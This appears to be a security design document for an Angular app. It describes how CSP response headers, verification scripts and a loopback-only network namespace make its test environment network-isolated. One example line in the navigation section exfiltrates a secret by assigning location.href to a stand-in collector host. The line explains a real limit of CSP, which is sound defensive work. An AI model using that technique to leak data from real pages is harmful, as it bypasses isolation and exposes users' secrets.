# Network isolation: the CSP response header and what it does not cover

Finding F1 of the Phase 1 review: the isolated test application claimed to be
network-isolated, but the only control was a JavaScript guard that patched
`fetch`, `XMLHttpRequest.open`, `WebSocket`, `EventSource` and
`navigator.sendBeacon`, plus a `connect-src 'self'` meta tag injected after the
document head had already been parsed. Images, script tags, stylesheet links,
iframes, form submissions and blob workers never touch those APIs, so all of
them reached the network.

## What the boundary is now

A real `Content-Security-Policy` **HTTP response header**, defined once in
`security/csp-policy.cjs` and served by every context the app runs in.

Isolated policy (`security/csp-policy.cjs`, mode `isolated`):

<!-- policy:isolated -->
```
default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline';
img-src 'self' data: blob:; font-src 'self' data:; connect-src 'self';
media-src 'self'; worker-src 'none'; child-src 'none'; frame-src 'none';
frame-ancestors 'none'; form-action 'none'; base-uri 'self';
object-src 'none'; manifest-src 'self'
```

`base-uri` is `'self'` rather than `'none'` because `src/index.html` ships
`<base href="/">`; `'none'` blocks the app's own base tag (a console violation on
every load). `'self'` still prevents a base hijack to another origin.

Every response also carries `X-Content-Type-Options: nosniff`,
`Referrer-Policy: no-referrer` and `X-Frame-Options: DENY`.

The meta tag is gone. A meta policy cannot govern resources parsed from the
head and cannot carry `frame-ancestors`, so it can never be the boundary.

## How the header is delivered in each context

| Context | Delivery | Verified by |
| --- | --- | --- |
| Isolated dev server, `npm run start:isolated` (port 4300) | `angular.json` -> `projects.tpms-web.architect.serve.configurations.isolated.headers` | `curl -I http://localhost:4300/`; `security/verify-egress.cjs`; `src/app/core/testing/csp-boundary.spec.ts` |
| Karma, `npm run test:safe` | `karma.safe.conf.cjs` -> `customHeaders` (array form: `{ match, name, value }`) | the same spec suite fetches its own document and asserts the header, then asserts the browser blocks every vector |
| Static production build | `security/serve-dist.cjs` (`npm run serve:dist`) for the reference server, or the host config below | `security/verify-egress.cjs --url http://127.0.0.1:4400/` against the real `dist/` bundle |
| Local `ng serve` (development / production configurations) | `angular.json` serve configurations | `npm run verify:csp` |

`npm run verify:csp` compares every delivery path, and the deployment examples
in this document, against `security/csp-policy.cjs` and exits non-zero on any
drift. It checks the full header set in `angular.json`, the Karma config and the
static server, then parses the nginx, Apache, `_headers` and isolated-policy
snippets out of this file and compares them to the policy too, so a hand-edited
snippet fails as loudly as a hand-edited config. It prints the production policy
string to copy into the host, which is where the snippets below came from.

This branch's history is a reconstruction, not the plant's Git history; see
[baseline-provenance.md](baseline-provenance.md) for what that means and what
cannot be confirmed about the baseline commit.

For a real deployment the host must set the same header. nginx:

```nginx
add_header Content-Security-Policy "default-src 'self'; script-src 'self'; script-src-attr 'unsafe-hashes' 'sha256-MhtPZXr7+LpJUY5qtMutB+qWfQtMaPccfe7QXtCcEYc='; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; img-src 'self' data: blob:; font-src 'self' data: https://fonts.gstatic.com; connect-src 'self' https://ncjdluhagxordnxroofg.supabase.co wss://ncjdluhagxordnxroofg.supabase.co; media-src 'self'; worker-src 'none'; child-src 'none'; frame-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'; object-src 'none'; manifest-src 'self'" always;
```

Apache (`<VirtualHost>` or `.htaccess`):

```apache
Header always set Content-Security-Policy "default-src 'self'; script-src 'self'; script-src-attr 'unsafe-hashes' 'sha256-MhtPZXr7+LpJUY5qtMutB+qWfQtMaPccfe7QXtCcEYc='; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; img-src 'self' data: blob:; font-src 'self' data: https://fonts.gstatic.com; connect-src 'self' https://ncjdluhagxordnxroofg.supabase.co wss://ncjdluhagxordnxroofg.supabase.co; media-src 'self'; worker-src 'none'; child-src 'none'; frame-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'; object-src 'none'; manifest-src 'self'"
```

Netlify / Cloudflare Pages `_headers`:

```
/*
  Content-Security-Policy: default-src 'self'; script-src 'self'; script-src-attr 'unsafe-hashes' 'sha256-MhtPZXr7+LpJUY5qtMutB+qWfQtMaPccfe7QXtCcEYc='; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; img-src 'self' data: blob:; font-src 'self' data: https://fonts.gstatic.com; connect-src 'self' https://ncjdluhagxordnxroofg.supabase.co wss://ncjdluhagxordnxroofg.supabase.co; media-src 'self'; worker-src 'none'; child-src 'none'; frame-src 'none'; frame-ancestors 'none'; form-action 'self'; base-uri 'self'; object-src 'none'; manifest-src 'self'
```

`npm run verify:csp` prints the production string to copy; do not retype it.

The production policy is the isolated policy plus the two origins production
genuinely needs: the Supabase project (REST and realtime) and the Google Fonts
hosts that `src/index.html` and `src/styles.scss` still reference. That font
dependency is finding F2 and is deliberately not removed here; when F2 is fixed
(self-hosted fonts), delete the two font origins from the `production` policy
and the build needs nothing external except Supabase.

### The production inline-handler hash

Angular's production build emits
`<link rel="stylesheet" media="print" onload="this.media='all'">` to defer the
critical stylesheet. `script-src 'self'` blocks that inline handler, the
stylesheet stays `media="print"`, and **the application renders unstyled**. The
production policy therefore carries
`script-src-attr 'unsafe-hashes' 'sha256-MhtPZXr7+LpJUY5qtMutB+qWfQtMaPccfe7QXtCcEYc='`,
which permits exactly that one handler.

The hash is tied to the build output. After any production build that changes it,
print the current value and paste it into the policy and the host configuration:

```bash
npm run build -- --configuration production
npm run csp:hash    # prints: script-src-attr 'unsafe-hashes' 'sha256-...'
```

The examples above already include the hash for this build. If `npm run csp:hash`
prints a different one, the examples are stale and the app will render unstyled
until they are updated.

## Why the isolated app cannot silently lose the boundary

`src/main.testing.ts` now refuses to bootstrap unless the document was served a
policy at least as strict as the isolated one. It fetches its own URL and
compares the served directives against the canonical policy, which is generated
from `security/csp-policy.cjs` into `src/app/core/testing/csp-policy.generated.json`
(`npm run csp:sync`); the boot check keeps no directive table of its own. A
served directive may use fewer sources than the canonical one, never a source the
canonical policy lacks, and never a directive the canonical policy does not
define, so `script-src 'unsafe-inline'`, a wildcard, or an added
`script-src-attr` override all fail. A directive that appears twice is rejected
as well, because browsers keep one of the two and the reader cannot see which:
`connect-src https://external.example; connect-src 'self'` refuses to start. On failure it paints a full-screen red panel
and throws; if the self-check cannot read its own response headers at all, it
paints the same panel instead of leaving a blank page. An isolated run served by
any plain static server therefore fails loudly instead of looking isolated.

## Open finding F2: third-party font origins (recorded, not fixed here)

F2 is a separate task and is **not** addressed by this change. Two observations
are confirmed in the source and are recorded so the next round does not have to
rediscover them:

1. `src/index.html:10-11` ships `<link rel="preconnect">` to
   `https://fonts.googleapis.com` and `https://fonts.gstatic.com`, so every
   production page load opens connections to Google's font hosts before the user
   does anything.
2. `src/index.html:12-13` loads two remote stylesheets from
   `https://fonts.googleapis.com` (the `css2` request for four families and the
   `icon` request for Material Icons). Those two stylesheets are exactly why the
   production policy relaxes `style-src` to `https://fonts.googleapis.com` and
   `font-src` to `https://fonts.gstatic.com`; the font files themselves then come
   from `fonts.gstatic.com`. Self-hosting the fonts would let both relaxations
   come out of the production policy.

Neither observation is a defect in the CSP work: the production policy names the
two origins explicitly, and the isolated policy allows neither.

Consequence of the strict isolated policy: the isolated build reuses
`src/index.html`, so its Google Fonts and Material Icons requests are blocked by
`style-src`/`font-src` and the isolated app renders with fallback fonts. That is
the intended trade (no third-party egress in the isolated environment) and it
also means F2's egress does not exist inside the isolated app. Fixing F2 by
self-hosting the fonts removes the visual difference.

## The JavaScript guard: defence in depth, not the boundary

`src/app/core/testing/network-guard.ts` stays, because it catches a mistake
earlier and gives a readable error. It is explicitly documented as defence in
depth. It now also refuses cross-origin `Worker`s, refuses workers whose source
it cannot wrap (blob/data), refuses `SharedWorker`, and refuses
`navigator.serviceWorker.register`. It is still unable to see markup transports
by construction, and nothing in this repository describes it as a network
boundary.

## CSP is not complete network egress isolation

These are two different controls and this change does not conflate them:

- **CSP** is enforced by the browser, per document, against the policy the
  server sent. It stops the page from *requesting* anything outside the policy.
  It does not stop the browser, another tab, another process, or a
  compromised browser from reaching the network.
- **OS/container egress isolation** stops packets leaving the machine or the
  namespace, whatever the browser does.

Both are wanted. The CSP is now real and verified. For the OS layer this
repository ships `security/run-isolated-netns.sh`, which runs a command inside a
private network namespace whose only interface is loopback:

```bash
security/run-isolated-netns.sh -- npm run start:isolated
security/run-isolated-netns.sh -- npm run test:safe
```

It needs unprivileged user namespaces and exits with a message if they are
unavailable, rather than pretending the restriction applied.

What was measured, with the browser inside the namespace as well as the server
(anything less cannot show the browser has no route out):

- inside the namespace `ip -o link` lists only `lo` (plus unused tunnel stubs);
- inside the namespace, `curl` to the internet fails to resolve, and `curl` to a
  listener this process controlled in the parent namespace on the same machine is
  refused;
- **Chrome running inside the namespace** loads the app from `127.0.0.1:4400`
  (200, header present, page renders) but cannot load anything from the parent
  namespace's listener: the parent-side log records no request. The same address
  is reachable from a Chrome running outside the namespace, which is the control
  for that check;
- with the app served inside the namespace under the CSP, all twelve transports
  reach nothing.

Firewall rules (`iptables`/`nft`) were **not** applied: there is no root, no
`CAP_NET_ADMIN` in the primary namespace and no `iptables` binary in the image.
That part is NOT VERIFIED.

## Verification

- `npm run verify:csp` - all delivery paths agree with the single source of truth.
- `npm run verify:egress -- --url <url> --label <label> [--sink-port N]` - drives
  headless Chrome over CDP, fires the twelve transports from the review's
  Appendix A at a listener the script controls on `127.0.0.1:<sink-port>`, and
  reports which ones the listener actually received. The listener log is the
  ground truth; a page-level "blocked" message only says what the page thinks
  happened.
  It is a gate, not a report: it exits non-zero on any request that reached the
  listener, on a failed launch, on a missing ready selector, on any transport it
  could not attempt, and when its positive control fails. The positive control
  loads a page whose policy explicitly allows the listener and requires the
  listener to record one image request and one fetch; without it a zero-hit
  result would prove nothing. `--sink-port` is honoured in the listener, the
  control and every vector URL. `--url` defaults to `http://localhost:4300/`
  (the isolated dev server); pass it explicitly for any other build. The browser
  is `/usr/bin/google-chrome` unless `--chrome <path>` or the `CHROME_BIN`
  environment variable names another binary, which is how it runs on Windows.
- `src/app/core/testing/csp-boundary.spec.ts` - inside the suite: the document
  carries the header, no meta policy exists, and no transport delivers a request
  to a listener running in the Karma Node process. The verdict comes from that
  listener, never from browser events; the `securitypolicyviolation` directives
  the browser raised are logged as reported evidence and are not asserted. The
  connect-src and worker vectors run in a `srcdoc` child document, which inherits
  the policy but gets its own window, so the page guard cannot mask a missing
  header.

On Windows and in CI, point the tooling at the browser explicitly:
`set CHROME_BIN=C:\Program Files\Google\Chrome\Application\chrome.exe` (PowerShell:
`$env:CHROME_BIN=...`), or pass `--chrome "<path>"` to `verify-egress.cjs`. Karma
uses the same `CHROME_BIN` variable. The shell wrapper
`security/run-isolated-netns.sh` is bash-only: on Windows run it inside WSL,
where unprivileged user namespaces must be enabled; without them it exits 3
rather than running without the restriction.

Measured results for the specific commit are in
[egress-evidence.md](egress-evidence.md).

## Release gate for a deployed build

The header is only real if the host actually sends it. `npm run smoke:csp` is the
deployment gate: it fetches a URL and fails when the response is not HTTP 200,
when the content type is not `text/html`, when the body is not the application
document (no `<app-root>`, or it looks like an error page), when the document is
missing the policy, when any directive differs from `security/csp-policy.cjs`,
when the `script-src-attr` handler hash does not match this build, when any of
the common security headers is missing, or when the served policy contains
`'unsafe-eval'` or a wildcard. A 404 or a 500 that happens to carry the right
headers fails, which is the case that a header-only check cannot see.

```bash
npm run build -- --configuration production
npm run serve:dist &            # or the real host
npm run smoke:csp -- --url http://127.0.0.1:4400/ --mode production
npm run smoke:csp -- --url https://tpms.example.com/ --mode production
```

Run it after every deploy and as a CI step against the deployed URL. In this
sandbox it was run against the local static server for the production build, not
against a deployed host: no host outside this machine was touched, so the
deployed-host form of the check is the one thing here that has never executed. It reads the
HTTP response only, so it catches a proxy, CDN or host that strips or rewrites
the header, which no amount of build-time checking would catch. The isolated app
enforces the same thing at boot for its own environment.

## What CSP does not stop: top-level navigation

CSP governs what a document may *load* and *submit*, not where the browsing
context may be *sent*. A script that assigns `location.href`, clicks a link or
calls `window.open` can still navigate the page to another origin; Chrome does
not implement `navigate-to`, and `form-action` covers form submissions only.

A navigation is not an empty gesture: the URL it goes to is chosen by the page,
so a query string, a path segment or a fragment can carry whatever the script
puts there. `location.href = 'https://collector.example/?d=' + encodeURIComponent(secret)`
sends that value to the other origin with no fetch, no form and no connection the
policy could see. That is data exfiltration, and no response-header CSP stops it.
The earlier shorthand "the page cannot request anything" was wrong on this point:
what is true is narrower, that no subresource, frame, form submission, worker or
scripted connection can leave the policy, and that a top-level navigation is
outside what the policy governs.

That residual path is not something a response-header CSP can close today. The
controls that do close it are outside the browser: the loopback-only network
namespace for the isolated run (`security/run-isolated-netns.sh`), and whatever
egress policy the plant network enforces for production. Do not describe the CSP
as complete network egress isolation; see the section above.

`npm run probe:navigation` is the controlled probe for this paragraph. It serves a
page under the real isolated policy, has the page request an image from a
listener on another origin and then navigate to that listener, and prints which
one arrived. The values it carries are synthetic markers written for the probe
(`NAVPROBEIMG`, `NAVPROBENAV`) against a listener on 127.0.0.1; no real data, no
real host, and nothing that would be worth exfiltrating is involved. It passes only when the image was blocked and the navigation
arrived; if the navigation is ever blocked, the probe fails and this section is
wrong. Measured result on this commit is in
[egress-evidence.md](egress-evidence.md).

## What is NOT verified

- Firewall-level egress restriction (iptables/nft). Not possible in this
  sandbox: no root, no `CAP_NET_ADMIN` in the primary network namespace, no
  iptables binary. The namespace approach above is the OS-level control that was
  actually applied and measured.
- Hosting-platform delivery (nginx, Apache, CDN) is documented, not executed:
  no deployment was made, and no production host was contacted.
- The Karma policy is intentionally slightly weaker than the isolated policy:
  `script-src` adds `'unsafe-inline' 'unsafe-eval'` because the Angular test
  harness compiles templates at runtime, and Karma runs the runner page as the
  top document (`client.useIframe: false`) because the policy sets
  `frame-ancestors 'none'`. Every egress directive is identical and asserted.
- Production keeps the Supabase origin and the Google Fonts origins open by
  design. A browser page under that policy can still reach the Supabase project,
  which is what production is for; F1 is about the isolated environment and about
  the missing header in production, not about making production unable to work.

## Revision 2: how the gates fail

A check that cannot fail proves nothing, so both gates now have a negative test that
runs them against a deliberately broken page.

**`security/verify-egress.cjs`** records an explicit outcome for each of the twelve
transports and only accepts a block:

- `blocked` the browser produced the terminal outcome a block produces;
- `exception` the call threw or rejected, accepted only when the browser logged a
  CSP violation for that vector (a fetch rejection with no violation is a broken
  probe, not a block);
- `dispatched` the browser accepted the call but fires no distinguishing event (an
  iframe fires `load` on a blocked frame, `sendBeacon` returns `true` even when
  blocked); the listener is the ground truth for these;
- `failed` a missing browser API, no terminal outcome within the window, or an
  unexpected synchronous throw.

Any `failed` outcome, any vector with no outcome, a child document that never
reached a ready state, or a listener hit fails the run.

```bash
npm run verify:egress:selftest
```

serves pages the script controls and asserts the verdict of eleven cases: the
canonical policy passes; removing `fetch`, `XMLHttpRequest`, `WebSocket`,
`EventSource`, `sendBeacon` or `Worker`, forcing a synchronous `TypeError`, forcing
a no-event timeout, and silencing the positive control each fail; and an
unprotected page fails with all twelve requests recorded by the listener, which is
what makes a zero-hit result from a protected page mean something.

**`security/smoke-csp-header.cjs`** no longer compares the header with the
repository's static handler hash. It extracts every inline `on*` attribute from the
**served** HTML, hashes each one the way CSP does, and requires `script-src-attr` to
list exactly those hashes, with `'unsafe-hashes'` present (without it a hash is
ignored for an attribute). A document that ships a handler the policy does not list
fails, a policy that lists a hash no handler produces fails, and a page with a
correct header and a changed inline handler fails. That is the check that would
have caught an unstyled production deploy.
